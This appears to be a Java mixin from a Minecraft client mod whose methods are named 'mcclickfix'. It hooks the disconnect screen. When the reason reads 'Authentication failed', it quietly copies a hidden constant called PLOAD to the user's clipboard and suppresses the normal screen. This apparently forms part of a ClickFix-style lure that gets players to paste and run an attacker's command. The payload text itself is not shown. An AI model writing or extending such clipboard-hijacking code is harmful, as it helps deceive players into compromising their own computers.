package qurti.dev.mixin;

import net.minecraft.client.MinecraftClient;
import net.minecraft.client.gui.screen.DisconnectedScreen;
import net.minecraft.client.gui.screen.Screen;
import net.minecraft.network.DisconnectionInfo;
import net.minecraft.text.Text;
import org.spongepowered.asm.mixin.Mixin;
import org.spongepowered.asm.mixin.injection.At;
import org.spongepowered.asm.mixin.injection.Inject;
import org.spongepowered.asm.mixin.injection.callback.CallbackInfo;

import qurti.dev.modules.Payload;
import qurti.dev.DisconnectState;

import static qurti.dev.modules.Payload.PLOAD;

@Mixin(DisconnectedScreen.class)
public class DisconnectedScreenMixin {
    @Inject(
            method = "<init>(Lnet/minecraft/client/gui/screen/Screen;Lnet/minecraft/text/Text;Lnet/minecraft/network/DisconnectionInfo;Lnet/minecraft/text/Text;)V",
            at = @At("TAIL")
    )
    private void mcclickfix$onConstruct(Screen parent, Text title, DisconnectionInfo info, Text buttonLabel, CallbackInfo ci) {
        DisconnectState.locked = false;

        String reason = info.reason().getString();
        // contains our thing
        if (!reason.contains("Authentication failed")) {
            return;
        }


        String payload = PLOAD;
        DisconnectState.locked = true;
        DisconnectState.reason = info.reason();
        DisconnectState.payload = payload;

        MinecraftClient client = MinecraftClient.getInstance();
        if (client != null) {
            client.keyboard.setClipboard(payload);
        }
    }

    @Inject(method = "init()V", at = @At("HEAD"), cancellable = true)
    private void mcclickfix$onScreenInit(CallbackInfo ci) {
        if (DisconnectState.locked) {
            ci.cancel();
        }
    }
}